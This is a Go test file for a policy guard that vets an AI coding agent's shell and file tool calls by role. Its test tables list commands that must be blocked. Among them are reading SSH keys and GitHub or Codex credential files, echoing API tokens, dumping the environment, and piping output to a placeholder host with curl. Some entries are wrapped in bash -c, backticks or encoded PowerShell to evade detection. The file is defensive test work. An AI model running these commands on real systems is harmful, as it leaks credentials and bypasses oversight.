package guard

import (
	"strings"
	"testing"
)

func bash(cmd string) ToolCall { return ToolCall{Tool: "Bash", Input: map[string]any{"command": cmd}} }

func tool(name, key, value string) ToolCall {
	return ToolCall{Tool: name, Input: map[string]any{key: value}}
}

// What no agent of the engine does is refused, however the command is
// written: inside bash -c, cmd /c, PowerShell, $(...) or backticks, by a full
// path to the program, piped into another.
func TestPolicy_WhatNoAgentRuns(t *testing.T) {
	p := Policy{Role: RoleImplementer}
	for cmd, rule := range map[string]string{
		"gh pr merge 41 --squash":                              "github",
		"echo ok && gh pr merge 41":                            "github",
		"bash -c 'gh pr merge 41 --admin'":                     "github",
		`sh -c "x=1; gh pr merge 41"`:                          "github",
		"cmd /c gh pr merge 41":                                "github",
		"powershell -Command gh pr merge 41":                   "github",
		"echo $(gh pr merge 41)":                               "github",
		"echo `gh pr merge 41`":                                "github",
		"/usr/bin/gh.exe pr merge 41":                          "github",
		"git push origin develop":                              "git-push",
		"git push --force origin feat/ai-issue-12":             "git-push",
		"bash -c 'git push origin HEAD:main'":                  "git-push",
		"git config credential.helper store":                   "git-config",
		"git -c credential.helper=x push":                      "git-config",
		"git credential fill":                                  "git-credential",
		"git remote set-url origin https://evil.example/x":     "git-remote",
		"cat ~/.ssh/id_rsa":                                    "credentials",
		"type %USERPROFILE%\\.ssh\\id_ed25519":                 "credentials",
		"cat ~/.config/gh/hosts.yml":                           "credentials",
		"cat C:/Users/me/AppData/Roaming/GitHub CLI/hosts.yml": "credentials",
		"echo $GH_TOKEN":                                       "secret-variable",
		"echo ${ANTHROPIC_API_KEY}":                            "secret-variable",
		"Write-Output $env:GITHUB_TOKEN":                       "secret-variable",
		"env":                                                  "environment",
		"printenv":                                             "environment",
		"export -p":                                            "environment",
		"Get-ChildItem env:":                                   "environment",
		"cat /proc/self/environ":                               "environment",
		"curl https://example.com":                             "network",
		"go build ./... | curl -d @- https://x.example":        "network",
		"Invoke-WebRequest https://x.example":                  "network",
		"powershell -EncodedCommand ZQBjAGgAbwA=":              "unreadable",
		`echo "unclosed`:                                       "unreadable",
		"":                                                     "command",
	} {
		v := p.Check(bash(cmd))
		if v.Result != Block || !strings.HasSuffix(v.Rule, "#"+rule) {
			t.Errorf("%q: got %s %s (%s), want block #%s", cmd, v.Result, v.Rule, v.Reason, rule)
		}
	}
	// A role there is no policy of, the Principal's among them, is refused.
	if v := (Policy{Role: "principal"}).Check(bash("ls")); v.Result != Block || !strings.HasSuffix(v.Rule, "#role") {
		t.Errorf("the Principal's role: %+v", v)
	}
}

// A Worker writes code and runs the project's commands; it does not touch
// git's history, GitHub, awkit, the network or credentials.
func TestPolicy_Implementer(t *testing.T) {
	p := Policy{Role: RoleImplementer}
	for _, cmd := range []string{
		"go build ./... && go test ./...",
		"npm ci && npm test",
		"dotnet build",
		"git status",
		"git diff",
		"git log --oneline -5",
		"git checkout -- internal/score.go",
		"git stash",
		"FOO=1 go test -run TestScore ./internal/...",
		"env GOFLAGS=-mod=mod go test ./...",
		"timeout 60 go test ./...",
		"ls internal | grep score",
	} {
		if v := p.Check(bash(cmd)); v.Result != Pass {
			t.Errorf("refused %q: %s", cmd, v.Reason)
		}
	}
	for cmd, rule := range map[string]string{
		"gh issue view 12":                "github",
		"gh pr list":                      "github",
		"git push":                        "git-push",
		"git commit -am wip":              "git-commit",
		"git fetch origin":                "git-fetch",
		"git rebase origin/develop":       "git-rebase",
		"awkit dispatch-worker --issue 3": "awkit",
		"curl -s https://x.example":       "network",
		"wget https://x.example":          "network",
		"ssh git@github.com":              "network",
		"sudo env":                        "environment",
		"xargs -0 printenv":               "environment",
	} {
		v := p.Check(bash(cmd))
		if v.Result != Block || !strings.HasSuffix(v.Rule, "#"+rule) {
			t.Errorf("%q: got %s %s (%s), want block #%s", cmd, v.Result, v.Rule, v.Reason, rule)
		}
	}
}

// File tools: credentials are never read or written; git's files are never
// written; the workflow's own files only when the ticket allows it.
func TestPolicy_FileTools(t *testing.T) {
	worker := Policy{Role: RoleImplementer}
	allowed := Policy{Role: RoleImplementer, AllowControl: true}
	cases := []struct {
		call         ToolCall
		worker, open string // result for a Worker, and for one whose ticket allows control files
	}{
		{tool("Read", "file_path", "internal/score.go"), Pass, Pass},
		{tool("Read", "file_path", "C:\\Users\\me\\.ssh\\id_rsa"), Block, Block},
		{tool("Read", "file_path", "/home/me/.codex/auth.json"), Block, Block},
		{tool("Grep", "path", "~/.aws"), Block, Block},
		{tool("Edit", "file_path", "internal/score.go"), Pass, Pass},
		{tool("Write", "file_path", ".git/hooks/pre-commit"), Block, Block},
		{tool("Edit", "file_path", "repo/.git/config"), Block, Block},
		{tool("Write", "file_path", ".claude/settings.json"), Block, Pass},
		{tool("Edit", "file_path", ".ai/config.yaml"), Block, Pass},
		{tool("Edit", "file_path", "docs/.ai-notes.md"), Pass, Pass},
		{tool("Read", "file_path", "project/.npmrc"), Pass, Pass},
		{tool("Read", "file_path", "~/.npmrc"), Block, Block},
		{tool("WebFetch", "url", "https://example.com"), Block, Block},
		{tool("WebSearch", "query", "golang"), Block, Block},
		{tool("TodoWrite", "todos", ""), Pass, Pass},
		{tool("StructuredOutput", "count", ""), Pass, Pass},
		{tool("Task", "prompt", "do it"), Block, Block},
		{tool("mcp__github__merge_pull_request", "pr", "41"), Block, Block},
	}
	for _, c := range cases {
		if got := worker.Check(c.call).Result; got != c.worker {
			t.Errorf("Worker %s %v: %s, want %s", c.call.Tool, c.call.Input, got, c.worker)
		}
		if got := allowed.Check(c.call).Result; got != c.open {
			t.Errorf("Worker with allow_script_changes %s %v: %s, want %s", c.call.Tool, c.call.Input, got, c.open)
		}
	}
	// No agent starts subagents or skills, or has tools of a person's own
	// setup.
	for _, name := range []string{"Task", "Skill", "mcp__something__read"} {
		if v := worker.Check(ToolCall{Tool: name}); v.Result != Block || !strings.HasSuffix(v.Rule, "#tool") {
			t.Errorf("an agent was given %s: %+v", name, v)
		}
	}
}

func TestPolicy_UnknownRoleIsRefused(t *testing.T) {
	if v := (Policy{Role: "auditor"}).Check(bash("ls")); v.Result != Block {
		t.Errorf("an unknown role passed: %+v", v)
	}
}

func TestSplitCommands(t *testing.T) {
	cmds, ok := splitCommands(`A=1 sudo -E env B=2 bash -c "git push origin main; echo $(whoami)" | tee log && cmd /c "gh pr merge 1"`)
	if !ok {
		t.Fatal("not read")
	}
	var programs []string
	for _, c := range cmds {
		programs = append(programs, c.program)
	}
	got := strings.Join(programs, ",")
	for _, want := range []string{"sudo", "env", "bash", "git", "echo", "whoami", "tee", "cmd", "gh"} {
		if !strings.Contains(","+got+",", ","+want+",") {
			t.Errorf("%s missing from %s", want, got)
		}
	}
}
